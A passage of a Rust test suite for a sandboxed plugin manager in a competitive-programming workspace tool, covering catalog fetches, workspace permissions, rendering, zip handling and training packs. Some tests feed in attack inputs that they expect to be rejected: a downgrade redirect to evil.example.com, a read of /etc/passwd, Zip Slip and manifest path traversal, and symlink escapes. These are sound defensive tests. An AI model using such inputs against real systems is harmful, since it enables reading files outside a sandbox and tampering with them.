    mgr.add_repo(url1, None).unwrap();
    mgr.add_repo(url2, Some(url2.to_string())).unwrap();
    mgr.add_repo(url3, Some("User Custom Name".to_string()))
        .unwrap();

    let mock_http = MockHttpClient::new(move |req| match req.url.as_str() {
        u if u == url1 => ok_json(r#"{"name": "Backfilled Repo 1", "plugins": []}"#),
        u if u == url2 => ok_json(r#"{"name": "Backfilled Repo 2", "plugins": []}"#),
        u if u == url3 => ok_json(r#"{"name": "Remote Name 3", "plugins": []}"#),
        other => Err(PluginError::Http(format!("unexpected {other}"))),
    });

    let _ = mgr.fetch_all_repo_catalogs(&mock_http).unwrap();
    let saved = mgr.list_repos().unwrap();
    assert_eq!(saved[0].name.as_deref(), Some("Backfilled Repo 1"));
    assert_eq!(saved[1].name.as_deref(), Some("Backfilled Repo 2"));
    assert_eq!(saved[2].name.as_deref(), Some("User Custom Name"));
}

#[test]
fn fetch_repo_catalog_follows_https_redirects_and_blocks_http_downgrade() {
    let data_dir = tempfile::tempdir().unwrap();
    let mgr = PluginManager::new(data_dir.path());

    // 1. HTTPS -> HTTPS 302 redirect (e.g. GitHub Release asset download) succeeds.
    let mock_http = MockHttpClient::new(|req| {
        if req.url == "https://github.com/org/repo/releases/download/latest/index.json" {
            let mut headers = std::collections::BTreeMap::new();
            headers.insert(
                "location".to_string(),
                "https://objects.githubusercontent.com/assets/index.json".to_string(),
            );
            Ok(HttpResponse {
                status: 302,
                headers,
                body: String::new(),
                body_base64: None,
            })
        } else if req.url == "https://objects.githubusercontent.com/assets/index.json" {
            ok_json(r#"{"name": "XCPC Official", "plugins": []}"#)
        } else {
            Err(PluginError::Http(format!("unexpected url {}", req.url)))
        }
    });
    let cat = mgr
        .fetch_repo_catalog(
            "https://github.com/org/repo/releases/download/latest/index.json",
            &mock_http,
        )
        .unwrap();
    assert_eq!(cat.name, "XCPC Official");

    // 2. HTTPS -> plaintext HTTP redirect must be rejected with HTTP_NOT_ALLOWED.
    let downgrade_http = MockHttpClient::new(|_req| {
        let mut headers = std::collections::BTreeMap::new();
        headers.insert(
            "location".to_string(),
            "http://evil.example.com/index.json".to_string(),
        );
        Ok(HttpResponse {
            status: 302,
            headers,
            body: String::new(),
            body_base64: None,
        })
    });
    let err = mgr
        .fetch_repo_catalog("https://github.com/org/repo/index.json", &downgrade_http)
        .unwrap_err();
    assert_eq!(err.code(), "HTTP_NOT_ALLOWED");
}

#[test]
fn http_fetch_base64_response_type() {
    let manifest = minimal_manifest("img-fetcher", &["img.example.com"], false);
    let mock_http = Arc::new(MockHttpClient::new(|req: &HttpRequest| {
        assert_eq!(req.response_type, crate::http::HttpResponseType::Base64);
        Ok(HttpResponse {
            status: 200,
            headers: BTreeMap::from([("content-type".to_string(), "image/png".to_string())]),
            body: String::new(),
            body_base64: Some("iVBORw0KGgo=".to_string()),
        })
    }));
    let host_ctx = HostContext {
        manifest,
        http_client: mock_http,
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };
    let src = r#"
        module.exports = {
            fetchAvatar() {
                const res = host.http.fetch({
                    url: "https://img.example.com/avatar.png",
                    responseType: "base64",
                });
                return { status: res.status, b64: res.body_base64, ct: res.headers["content-type"] };
            }
        };
    "#;
    let res = PluginRuntime::call_function(src, "fetchAvatar", &[], &host_ctx).unwrap();
    assert_eq!(res.value["status"], 200);
    assert_eq!(res.value["b64"], "iVBORw0KGgo=");
    assert_eq!(res.value["ct"], "image/png");
}

#[test]
fn phase7a_template_plugin_scaffold_check_pack_install_and_mounts() {
    let dir = tempfile::tempdir().unwrap();
    let plugin_src = dir.path().join("icpc-asia-pack");
    crate::init_plugin_scaffold(&plugin_src, crate::ScaffoldKind::Template).unwrap();

    // Pure template plugin does not have index.js and does not trigger pending_trust.
    assert!(!plugin_src.join("index.js").exists());
    assert!(plugin_src.join("templates/sample.typ").is_file());
    assert!(plugin_src.join("assets/badge.svg").is_file());

    let manifest = PluginManifest::from_file(&plugin_src.join("manifest.toml")).unwrap();
    assert!(!manifest.requires_script_entry());
    assert!(!manifest.requires_trust());
    assert_eq!(manifest.templates.len(), 1);
    assert_eq!(manifest.templates[0].id, "sample");

    // `check_plugin_dir` validates Typst compilation, #let render, and #let schema.
    let report = crate::check_plugin_dir(&plugin_src);
    assert!(report.ok, "check failed: {:?}", report.issues);

    // `pack_plugin_dir` bundles manifest, template, and assets into a clean zip.
    let zip_out = dir.path().join("icpc-asia-pack.zip");
    let pack = crate::pack_plugin_dir(&plugin_src, Some(&zip_out)).unwrap();
    assert!(pack.files.iter().any(|f| f == "manifest.toml"));
    assert!(pack.files.iter().any(|f| f == "templates/sample.typ"));
    assert!(pack.files.iter().any(|f| f == "assets/badge.svg"));

    // Install from zip into PluginManager and verify mount discovery (no pending_trust).
    let data_dir = dir.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.install_from_zip(&zip_out).unwrap();
    assert!(!installed.pending_trust);
    assert!(installed.enabled);

    let mounts = pm.list_plugin_template_mounts();
    assert_eq!(mounts.len(), 1);
    assert_eq!(mounts[0].plugin_id, "icpc-asia-pack");
    assert_eq!(mounts[0].templates.len(), 1);
    assert_eq!(mounts[0].templates[0].id, "sample");

    // Disabling the plugin removes it from active mounts.
    pm.set_enabled("icpc-asia-pack", false).unwrap();
    assert!(pm.list_plugin_template_mounts().is_empty());
}

#[test]
fn phase7a_template_plugin_rejects_bad_manifest_and_missing_render() {
    let dir = tempfile::tempdir().unwrap();
    let bad = dir.path().join("bad-tpl");
    std::fs::create_dir_all(bad.join("templates")).unwrap();
    std::fs::write(
        bad.join("manifest.toml"),
        r#"
id = "bad-tpl"
name = "Bad"
version = "0.1.0"
capabilities = ["template"]

[[templates]]
id = "broken"
entry = "templates/broken.typ"
"#,
    )
    .unwrap();
    std::fs::write(bad.join("templates/broken.typ"), "#let x = 1\n").unwrap();

    let report = crate::check_plugin_dir(&bad);
    assert!(!report.ok);
    assert!(
        report
            .issues
            .iter()
            .any(|i| i.code == "TEMPLATE_COMPILE_ERROR")
    );
}

#[test]
fn phase7b_workspace_read_write_permissions_and_guardrails() {
    let dir = tempfile::tempdir().unwrap();
    let ws = xcpc_storage::init_workspace(dir.path()).unwrap();
    ws.create_problem("alpha", "Alpha Problem").unwrap();
    // Inject an unknown custom TOML field to verify `updateProblem` preserves it.
    let toml_path = dir.path().join("problems/alpha/problem.toml");
    let orig_toml = std::fs::read_to_string(&toml_path).unwrap();
    std::fs::write(
        &toml_path,
        format!("{orig_toml}\ncustom_note = \"keep-me\"\n"),
    )
    .unwrap();
    ws.write(
        "contests/c1/contest.toml",
        b"name = \"Contest One\"\n[[problem]]\nlabel = \"A\"\nid = \"alpha\"\n",
    )
    .unwrap();
    ws.create_snippet(
        "dsu",
        &xcpc_domain::SnippetMeta {
            title: "Disjoint Set Union".into(),
            tags: vec!["ds".into()],
            ..Default::default()
        },
        Some("struct DSU {};\n"),
        Some("Path compression."),
    )
    .unwrap();
    ws.write(
        "trds/main-trd/trd.toml",
        b"name = \"Team Reference\"\n[[section]]\ntitle = \"DS\"\nsnippets = [\"dsu\"]\n",
    )
    .unwrap();

    let bridge = Arc::new(crate::StorageWorkspaceBridge::new(ws.clone()));

    let mut manifest = minimal_manifest("ws-rw", &[], true);
    manifest.permissions.workspace_write = true;
    let ctx_rw = HostContext {
        manifest: manifest.clone(),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: Some(Arc::clone(&bridge) as Arc<dyn WorkspaceReader>),
        workspace_writer: Some(Arc::clone(&bridge) as Arc<dyn crate::WorkspaceWriter>),
        limits: SandboxLimits::default(),
    };

    let src = r###"
        module.exports = {
            readAll() {
                const problems = host.workspace.listProblems();
                const prob = host.workspace.getProblem("alpha");
                const contests = host.workspace.listContests();
                const contest = host.workspace.getContest("c1");
                const snippets = host.workspace.listSnippets();
                const snippet = host.workspace.getSnippet("dsu");
                const trds = host.workspace.listTrds();
                const trd = host.workspace.getTrd("main-trd");
                return {
                    problems,
                    prob,
                    contests,
                    contest,
                    snippets,
                    snippet,
                    trds,
                    trd,
                    hasDeleteProblem: typeof host.workspace.deleteProblem !== "undefined",
                    hasDeleteSnippet: typeof host.workspace.deleteSnippet !== "undefined",
                    hasUnfreeze: typeof host.workspace.unfreezeContest !== "undefined",
                };
            },
            writeFlow() {
                const created = host.workspace.createProblem({
                    id: "beta",
                    title: "Beta Sum",
                    tags: ["math", "dp"],
                    difficulty: 3,
                    timeLimit: "2s",
                    memoryLimit: "512 MiB",
                    statementMd: "## 题目描述\n\nCompute $a + b$.\n",
                    editorialMd: "Add them.\n",
                    samples: [{ input: "1 2\n", output: "3\n" }],
                });
                const updated = host.workspace.updateProblem("alpha", {
                    title: "Alpha Renamed",
                    tags: ["graph"],
                    difficulty: null,
                    timeLimit: "1.5s",
                });
                const sampleRes = host.workspace.setSamples("beta", [
                    { input: "1 2\n", output: "3\n" },
                    { input: "10 20\n", output: "30\n" },
                ]);
                const snipCreated = host.workspace.upsertSnippet({
                    id: "seg-tree",
                    title: "Segment Tree",
                    tags: ["ds", "tree"],
                    code: "struct SegTree {};\n",
                    timeComplexity: "O(log n)",
                    description: "Point update range query",
                    notesMd: "Iterative variant.",
                });
                const snipUpdated = host.workspace.upsertSnippet({
                    id: "seg-tree",
                    title: "Segment Tree v2",
                    code: "struct SegTreeV2 {};\n",
                });
                return { created, updated, sampleRes, snipCreated, snipUpdated };
            },
            createDup() {
                return host.workspace.createProblem({ id: "beta", title: "Dup" });
            },
            tooManySamples() {
                const arr = [];
                for (let i = 0; i < 65; i++) arr.push({ input: "1\n", output: "1\n" });
                return host.workspace.setSamples("beta", arr);
            }
        };
    "###;

    // 1. All 8 read methods succeed, and no raw host paths or forbidden methods are exposed.
    let read_res = PluginRuntime::call_function(src, "readAll", &[], &ctx_rw).unwrap();
    let read_str = serde_json::to_string(&read_res.value).unwrap();
    assert!(
        !read_str.contains(&dir.path().display().to_string()),
        "must not leak host workspace path: {read_str}"
    );
    assert_eq!(read_res.value["problems"].as_array().unwrap().len(), 1);
    assert_eq!(read_res.value["prob"]["id"], "alpha");
    assert_eq!(read_res.value["contests"][0]["id"], "c1");
    assert_eq!(read_res.value["contest"]["problems"][0]["id"], "alpha");
    assert_eq!(read_res.value["snippets"][0]["id"], "dsu");
    assert_eq!(read_res.value["snippet"]["code"], "struct DSU {};\n");
    assert_eq!(read_res.value["trds"][0]["id"], "main-trd");
    assert_eq!(read_res.value["trd"]["title"], "Team Reference");
    assert_eq!(read_res.value["hasDeleteProblem"], false);
    assert_eq!(read_res.value["hasDeleteSnippet"], false);
    assert_eq!(read_res.value["hasUnfreeze"], false);

    // 2. All 4 write methods succeed and preserve unknown TOML fields.
    let write_res = PluginRuntime::call_function(src, "writeFlow", &[], &ctx_rw).unwrap();
    assert_eq!(write_res.value["created"]["id"], "beta");
    assert_eq!(write_res.value["created"]["difficulty"], 3);
    assert!(write_res.value["updated"]["difficulty"].is_null());
    assert_eq!(write_res.value["updated"]["title"], "Alpha Renamed");
    assert_eq!(write_res.value["sampleRes"]["count"], 2);
    assert_eq!(write_res.value["snipCreated"]["id"], "seg-tree");
    assert_eq!(write_res.value["snipUpdated"]["title"], "Segment Tree v2");
    let preserved_toml = std::fs::read_to_string(&toml_path).unwrap();
    assert!(
        preserved_toml.contains("custom_note = \"keep-me\""),
        "unknown TOML field must be preserved: {preserved_toml}"
    );

    // 3. Duplicate createProblem fails with ALREADY_EXISTS.
    let dup_err = PluginRuntime::call_function(src, "createDup", &[], &ctx_rw).unwrap_err();
    assert_eq!(dup_err.code(), "ALREADY_EXISTS");

    // 4. >64 samples rejected with INVALID_ARGUMENT.
    let samples_err =
        PluginRuntime::call_function(src, "tooManySamples", &[], &ctx_rw).unwrap_err();
    assert_eq!(samples_err.code(), "INVALID_ARGUMENT");

    // 5. Missing workspace_write permission fails with PERMISSION_DENIED.
    let ctx_ro_perm = HostContext {
        manifest: minimal_manifest("ws-ro-only", &[], true),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: Some(Arc::clone(&bridge) as Arc<dyn WorkspaceReader>),
        workspace_writer: Some(Arc::clone(&bridge) as Arc<dyn crate::WorkspaceWriter>),
        limits: SandboxLimits::default(),
    };
    let perm_err = PluginRuntime::call_function(src, "writeFlow", &[], &ctx_ro_perm).unwrap_err();
    assert_eq!(perm_err.code(), "PERMISSION_DENIED");

    // 6. Read-only workspace rejects writes with WORKSPACE_READ_ONLY.
    let ws_ro = xcpc_storage::Workspace::open(dir.path(), true).unwrap();
    let ro_bridge = Arc::new(crate::StorageWorkspaceBridge::new(ws_ro));
    let ctx_ro_ws = HostContext {
        manifest: manifest.clone(),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: Some(Arc::clone(&ro_bridge) as Arc<dyn WorkspaceReader>),
        workspace_writer: Some(Arc::clone(&ro_bridge) as Arc<dyn crate::WorkspaceWriter>),
        limits: SandboxLimits::default(),
    };
    let ro_err = PluginRuntime::call_function(src, "createDup", &[], &ctx_ro_ws).unwrap_err();
    assert_eq!(ro_err.code(), "WORKSPACE_READ_ONLY");

    // 7. Trust escalation: adding workspace_write after trusting workspace_read resets pending_trust.
    let data_dir = dir.path().join("data");
    let plugin_src = dir.path().join("esc-plugin");
    std::fs::create_dir_all(&plugin_src).unwrap();
    std::fs::write(plugin_src.join("index.js"), "module.exports = {};\n").unwrap();
    std::fs::write(
        plugin_src.join("manifest.toml"),
        r#"
id = "esc-plugin"
name = "Esc"
version = "0.1.0"
capabilities = ["tool"]
[permissions]
workspace_read = true
"#,
    )
    .unwrap();
    let pm = PluginManager::new(&data_dir);
    let inst = pm.install_from_dir(&plugin_src).unwrap();
    assert!(inst.pending_trust);
    pm.trust_plugin("esc-plugin").unwrap();
    let trusted = pm.list_plugins().unwrap();
    assert!(
        !trusted
            .iter()
            .find(|p| p.manifest.id == "esc-plugin")
            .unwrap()
            .pending_trust
    );
    // Escalate manifest with workspace_write = true -> must re-trigger pending_trust.
    std::fs::write(
        data_dir.join("plugins/esc-plugin/manifest.toml"),
        r#"
id = "esc-plugin"
name = "Esc"
version = "0.2.0"
capabilities = ["tool"]
[permissions]
workspace_read = true
workspace_write = true
"#,
    )
    .unwrap();
    let after_esc = pm.list_plugins().unwrap();
    assert!(
        after_esc
            .iter()
            .find(|p| p.manifest.id == "esc-plugin")
            .unwrap()
            .pending_trust
    );
}

#[test]
fn phase7c_render_typst_math_archive_and_crypto_host_apis() {
    let host_ctx = HostContext {
        manifest: minimal_manifest("cap-v2", &[], false),
        http_client: Arc::new(MockHttpClient::new(|_| ok_json("{}"))),
        credentials: Arc::new(MemoryCredentialStore::new()),
        kv: Arc::new(KvStore::in_memory()),
        workspace: None,
        workspace_writer: None,
        limits: SandboxLimits::default(),
    };

    let src = r#"
        module.exports = {
            runAll() {
                const svgOut = host.render.renderTypst("= Hello\n$a^2 + b^2 = c^2$", {
                    format: "svg",
                    widthPt: 220,
                    theme: "light",
                });
                const pngOut = host.render.renderTypst("Dark *text*", {
                    format: "png",
                    scale: 1.5,
                    theme: "dark",
                });
                const mathSvg = host.render.renderMath("\\sum_{i=1}^n i = \\frac{n(n+1)}{2}", {
                    display: true,
                    format: "svg",
                });
                const mathPng = host.render.renderMath("\\alpha + \\beta", {
                    display: false,
                    format: "png",
                    scale: 2.0,
                });

                const zipB64 = host.archive.createZip([
                    { path: "a/hello.txt", text: "hello world" },
                    { path: "bin/data.bin", base64: "AAECAw==" },
                ]);
                const listed = host.archive.listZip(zipB64);
                const readAll = host.archive.readZip(zipB64);
                const readFiltered = host.archive.readZip(zipB64, { paths: ["a/hello.txt"], asText: true });

                const hashUtf8 = host.crypto.sha256("abc");
                const hashB64 = host.crypto.sha256("YWJj", "base64");

                return {
                    svgOut,
                    pngOut,
                    mathSvg,
                    mathPng,
                    listed,
                    readAll,
                    readFiltered,
                    hashUtf8,
                    hashB64,
                };
            },
            tryDiskRead() {
                return host.render.renderTypst('#read("/etc/passwd")');
            },
            tryZipSlip() {
                return host.archive.createZip([{ path: "../escape.txt", text: "nope" }]);
            }
        };
    "#;

    let res = PluginRuntime::call_function(src, "runAll", &[], &host_ctx).unwrap();
    assert!(
        res.value["svgOut"]["svg"]
            .as_str()
            .unwrap()
            .contains("<svg")
    );
    assert!(res.value["svgOut"]["width"].as_f64().unwrap() > 0.0);
    assert!(
        !res.value["pngOut"]["pngBase64"]
            .as_str()
            .unwrap()
            .is_empty()
    );
    assert!(
        res.value["mathSvg"]["svg"]
            .as_str()
            .unwrap()
            .contains("<svg")
    );
    assert!(
        !res.value["mathPng"]["pngBase64"]
            .as_str()
            .unwrap()
            .is_empty()
    );

    assert_eq!(res.value["listed"].as_array().unwrap().len(), 2);
    assert_eq!(res.value["readAll"].as_array().unwrap().len(), 2);
    assert_eq!(res.value["readFiltered"].as_array().unwrap().len(), 1);
    assert_eq!(res.value["readFiltered"][0]["text"], "hello world");

    const SHA256_ABC: &str = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad";
    assert_eq!(res.value["hashUtf8"], SHA256_ABC);
    assert_eq!(res.value["hashB64"], SHA256_ABC);

    // Pure-memory fragment renderer must block host disk reads.
    let disk_err = PluginRuntime::call_function(src, "tryDiskRead", &[], &host_ctx).unwrap_err();
    assert_eq!(disk_err.code(), "RENDER_ERROR");

    // createZip must reject Zip Slip path traversal.
    let slip_err = PluginRuntime::call_function(src, "tryZipSlip", &[], &host_ctx).unwrap_err();
    assert_eq!(slip_err.code(), "ZIP_SLIP");

    // Direct Rust archive tests: reject symlink entries and oversized ZIP bombs.
    use base64::Engine as _;
    let mut cursor = std::io::Cursor::new(Vec::<u8>::new());
    {
        let mut w = zip::ZipWriter::new(&mut cursor);
        w.add_symlink(
            "link",
            "/etc/passwd",
            zip::write::SimpleFileOptions::default(),
        )
        .unwrap();
        w.finish().unwrap();
    }
    let symlink_zip = base64::engine::general_purpose::STANDARD.encode(cursor.into_inner());
    let sym_err = crate::read_zip(&symlink_zip, None, true).unwrap_err();
    assert_eq!(sym_err.code(), "ZIP_SLIP");
}

#[test]
fn phase8c_training_pack_scaffold_check_pack_install_and_load_roundtrip() {
    let tmp = tempfile::tempdir().unwrap();
    let plugin_dir = tmp.path().join("oi-noip-pack");
    crate::init_plugin_scaffold(&plugin_dir, crate::ScaffoldKind::TrainingPack).unwrap();

    // Pure training_pack plugin has no index.js and does not trigger pending_trust.
    assert!(!plugin_dir.join("index.js").exists());
    assert!(plugin_dir.join("manifest.toml").is_file());
    assert!(plugin_dir.join("trees/starter.toml").is_file());
    assert!(plugin_dir.join("achievements/starter.toml").is_file());

    let manifest = PluginManifest::from_file(&plugin_dir.join("manifest.toml")).unwrap();
    assert!(manifest.has_capability(PluginCapability::TrainingPack));
    assert!(!manifest.requires_script_entry());
    assert!(!manifest.requires_trust());
    assert_eq!(manifest.skill_trees.len(), 1);
    assert_eq!(manifest.skill_trees[0].mode, crate::SkillTreeMode::Preset);
    assert_eq!(manifest.achievement_packs.len(), 1);

    // `init_plugin_scaffold_vite` with TrainingPack delegates to declarative scaffold.
    let vite_dir = tmp.path().join("oi-vite-pack");
    crate::init_plugin_scaffold_vite(&vite_dir, crate::ScaffoldKind::TrainingPack).unwrap();
    assert!(!vite_dir.join("package.json").exists());
    assert!(vite_dir.join("trees/starter.toml").is_file());

    // `check_plugin_dir` passes with 0 issues.
    let check = crate::check_plugin_dir(&plugin_dir);
    assert!(check.ok, "unexpected check issues: {:?}", check.issues);
    assert!(check.exports.is_empty());
    assert!(!check.has_ui);

    // `pack_plugin_dir` creates a clean zip containing manifest + tree + achievement TOMLs.
    let zip_path = tmp.path().join("oi-noip-pack.zip");
    let pack = crate::pack_plugin_dir(&plugin_dir, Some(&zip_path)).unwrap();
    assert!(pack.files.contains(&"manifest.toml".to_string()));
    assert!(pack.files.contains(&"trees/starter.toml".to_string()));
    assert!(
        pack.files
            .contains(&"achievements/starter.toml".to_string())
    );

    // Install from zip into PluginManager -> no pending_trust, loads preset & achievements.
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);
    let installed = pm.install_from_zip(&zip_path).unwrap();
    assert_eq!(installed.manifest.id, "oi-noip-pack");
    assert!(!installed.pending_trust);
    assert!(installed.enabled);

    let loaded = pm.load_training_packs();
    assert!(loaded.errors.is_empty(), "errors: {:?}", loaded.errors);
    assert_eq!(loaded.presets.len(), 1);
    assert_eq!(loaded.presets[0].id, "plugin:oi-noip-pack/starter");
    assert_eq!(loaded.presets[0].plugin_id, "oi-noip-pack");
    assert_eq!(loaded.presets[0].tree.nodes.len(), 3);
    assert_eq!(loaded.overlays.len(), 1);
    assert_eq!(loaded.overlays[0].plugin_id, "oi-noip-pack");
    assert!(loaded.overlays[0].tree_overlay.is_none());
    assert_eq!(loaded.overlays[0].achievements.len(), 1);

    // Disabling the plugin removes its presets and overlays cleanly.
    pm.set_enabled("oi-noip-pack", false).unwrap();
    let after_disable = pm.load_training_packs();
    assert!(after_disable.presets.is_empty());
    assert!(after_disable.overlays.is_empty());
}

#[test]
fn phase8c_training_pack_overlay_sorting_and_template_combo_no_js() {
    let tmp = tempfile::tempdir().unwrap();
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);

    // Helper to write an overlay training_pack plugin directly into `<dataDir>/plugins/<id>`.
    let write_overlay_plugin = |id: &str, node_id: &str| {
        let dir = data_dir.join("plugins").join(id);
        std::fs::create_dir_all(dir.join("trees")).unwrap();
        std::fs::write(
            dir.join("manifest.toml"),
            format!(
                r#"id = "{id}"
name = "Pack {id}"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "extra"
name = "Extra {id}"
mode = "overlay"
entry = "trees/extra.toml"
"#
            ),
        )
        .unwrap();
        std::fs::write(
            dir.join("trees/extra.toml"),
            format!(
                r#"[[nodes]]
id = "{node_id}"
domain = "graph"
name = "Custom {node_id}"
col = 3
prereqs = ["flow"]
tags = ["{node_id}"]
"#
            ),
        )
        .unwrap();
    };

    write_overlay_plugin("zeta-pack", "zeta-node");
    write_overlay_plugin("alpha-pack", "alpha-node");

    let loaded = pm.load_training_packs();
    assert!(loaded.errors.is_empty());
    assert_eq!(loaded.overlays.len(), 2);
    // Deterministic lexicographical sort by plugin_id.
    assert_eq!(loaded.overlays[0].plugin_id, "alpha-pack");
    assert_eq!(loaded.overlays[1].plugin_id, "zeta-pack");
    assert_eq!(
        loaded.overlays[0].tree_overlay.as_ref().unwrap().nodes[0].id,
        "alpha-node"
    );

    // Combined template + training_pack manifest still requires no index.js and no trust gate.
    let combo = PluginManifest::from_toml_str(
        r#"id = "combo-pack"
name = "Combo Pack"
version = "0.1.0"
capabilities = ["template", "training_pack"]

[[templates]]
id = "custom"
entry = "templates/custom.typ"

[[skill_trees]]
id = "extra"
name = "Extra"
mode = "overlay"
entry = "trees/extra.toml"
"#,
    )
    .unwrap();
    assert!(!combo.requires_script_entry());
    assert!(!combo.requires_trust());
}

#[test]
fn phase8c_training_pack_rejects_cycles_traversal_symlinks_limits_and_invalid_rules() {
    let tmp = tempfile::tempdir().unwrap();

    // 1. Path traversal in manifest.toml is rejected at manifest parse time.
    let traversal_err = PluginManifest::from_toml_str(
        r#"id = "evil-traversal"
name = "Evil"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "bad"
name = "Bad"
mode = "preset"
entry = "../escape.toml"
"#,
    )
    .unwrap_err();
    assert_eq!(traversal_err.code(), "INVALID_MANIFEST");

    // 2. Empty training_pack (no skill_trees and no achievement_packs) is rejected.
    let empty_err = PluginManifest::from_toml_str(
        r#"id = "empty-pack"
name = "Empty"
version = "0.1.0"
capabilities = ["training_pack"]
"#,
    )
    .unwrap_err();
    assert_eq!(empty_err.code(), "INVALID_MANIFEST");

    // 3. Cycle in preset skill tree is rejected by check_plugin_dir and skipped by load_training_packs.
    let data_dir = tmp.path().join("data");
    let pm = PluginManager::new(&data_dir);

    let cycle_dir = data_dir.join("plugins/cycle-pack");
    std::fs::create_dir_all(cycle_dir.join("trees")).unwrap();
    std::fs::write(
        cycle_dir.join("manifest.toml"),
        r#"id = "cycle-pack"
name = "Cycle Pack"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "cyclic"
name = "Cyclic"
mode = "preset"
entry = "trees/cyclic.toml"
"#,
    )
    .unwrap();
    std::fs::write(
        cycle_dir.join("trees/cyclic.toml"),
        r#"[[domains]]
id = "d"
name = "D"

[[nodes]]
id = "a"
domain = "d"
name = "A"
col = 0
prereqs = ["b"]

[[nodes]]
id = "b"
domain = "d"
name = "B"
col = 1
prereqs = ["a"]
"#,
    )
    .unwrap();
    let cycle_check = crate::check_plugin_dir(&cycle_dir);
    assert!(!cycle_check.ok);
    assert!(
        cycle_check
            .issues
            .iter()
            .any(|i| i.message.contains("cycle")),
        "expected cycle error, got: {:?}",
        cycle_check.issues
    );

    // 4. Symlink escape inside trees/ is rejected.
    #[cfg(unix)]
    {
        let outside_toml = tmp.path().join("outside.toml");
        std::fs::write(&outside_toml, "domains = []\nnodes = []\n").unwrap();
        let sym_dir = data_dir.join("plugins/symlink-pack");
        std::fs::create_dir_all(sym_dir.join("trees")).unwrap();
        std::fs::write(
            sym_dir.join("manifest.toml"),
            r#"id = "symlink-pack"
name = "Symlink Pack"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "sym"
name = "Sym"
mode = "preset"
entry = "trees/sym.toml"
"#,
        )
        .unwrap();
        std::os::unix::fs::symlink(&outside_toml, sym_dir.join("trees/sym.toml")).unwrap();
        let sym_check = crate::check_plugin_dir(&sym_dir);
        assert!(!sym_check.ok);
        assert!(
            sym_check.issues.iter().any(|i| i.code == "SYMLINK_ESCAPE"),
            "expected SYMLINK_ESCAPE, got: {:?}",
            sym_check.issues
        );
    }

    // 5. Invalid achievement icon (outside host whitelist) is rejected.
    let bad_icon_dir = data_dir.join("plugins/bad-icon-pack");
    std::fs::create_dir_all(bad_icon_dir.join("achievements")).unwrap();
    std::fs::write(
        bad_icon_dir.join("manifest.toml"),
        r#"id = "bad-icon-pack"
name = "Bad Icon"
version = "0.1.0"
capabilities = ["training_pack"]

[[achievement_packs]]
id = "p"
name = "P"
entry = "achievements/p.toml"
"#,
    )
    .unwrap();
    std::fs::write(
        bad_icon_dir.join("achievements/p.toml"),
        r#"[[achievements]]
id = "a1"
title = "Bad Icon"
icon = "not-a-whitelisted-icon"
kind = "tiered"
tiers = [1, 2]
[achievements.rule]
metric = "ac_count"
"#,
    )
    .unwrap();
    let bad_icon_check = crate::check_plugin_dir(&bad_icon_dir);
    assert!(!bad_icon_check.ok);
    assert!(
        bad_icon_check
            .issues
            .iter()
            .any(|i| i.message.contains("unsupported icon")),
        "expected unsupported icon error, got: {:?}",
        bad_icon_check.issues
    );

    // 6. Invalid achievement metric is rejected.
    let bad_metric_dir = data_dir.join("plugins/bad-metric-pack");
    std::fs::create_dir_all(bad_metric_dir.join("achievements")).unwrap();
    std::fs::write(
        bad_metric_dir.join("manifest.toml"),
        r#"id = "bad-metric-pack"
name = "Bad Metric"
version = "0.1.0"
capabilities = ["training_pack"]

[[achievement_packs]]
id = "p"
name = "P"
entry = "achievements/p.toml"
"#,
    )
    .unwrap();
    std::fs::write(
        bad_metric_dir.join("achievements/p.toml"),
        r#"[[achievements]]
id = "a1"
title = "Bad Metric"
icon = "trophy"
kind = "tiered"
tiers = [1, 2]
[achievements.rule]
metric = "arbitrary_js_eval"
"#,
    )
    .unwrap();
    let bad_metric_check = crate::check_plugin_dir(&bad_metric_dir);
    assert!(!bad_metric_check.ok);

    // 7. Node count > 256 is rejected.
    let too_many_nodes_dir = tmp.path().join("too-many-nodes");
    std::fs::create_dir_all(too_many_nodes_dir.join("trees")).unwrap();
    std::fs::write(
        too_many_nodes_dir.join("manifest.toml"),
        r#"id = "too-many-nodes"
name = "Too Many Nodes"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "huge"
name = "Huge"
mode = "preset"
entry = "trees/huge.toml"
"#,
    )
    .unwrap();
    let mut huge_toml = String::from("[[domains]]\nid = \"d\"\nname = \"D\"\n");
    for i in 0..=xcpc_domain::MAX_SKILL_TREE_NODES {
        huge_toml.push_str(&format!(
            "[[nodes]]\nid = \"n{i}\"\ndomain = \"d\"\nname = \"N{i}\"\ncol = 0\n"
        ));
    }
    std::fs::write(too_many_nodes_dir.join("trees/huge.toml"), huge_toml).unwrap();
    let huge_check = crate::check_plugin_dir(&too_many_nodes_dir);
    assert!(!huge_check.ok);
    assert!(
        huge_check
            .issues
            .iter()
            .any(|i| i.message.contains("maximum is 256")),
        "expected node limit error, got: {:?}",
        huge_check.issues
    );

    // 8. Total pack size > 2 MiB is rejected.
    let oversize_dir = tmp.path().join("oversize-pack");
    std::fs::create_dir_all(oversize_dir.join("trees")).unwrap();
    std::fs::write(
        oversize_dir.join("manifest.toml"),
        r#"id = "oversize-pack"
name = "Oversize"
version = "0.1.0"
capabilities = ["training_pack"]

[[skill_trees]]
id = "big"
name = "Big"
mode = "preset"
entry = "trees/big.toml"
"#,
    )
    .unwrap();
    let mut big_toml = String::from("[[domains]]\nid = \"d\"\nname = \"D\"\n# ");
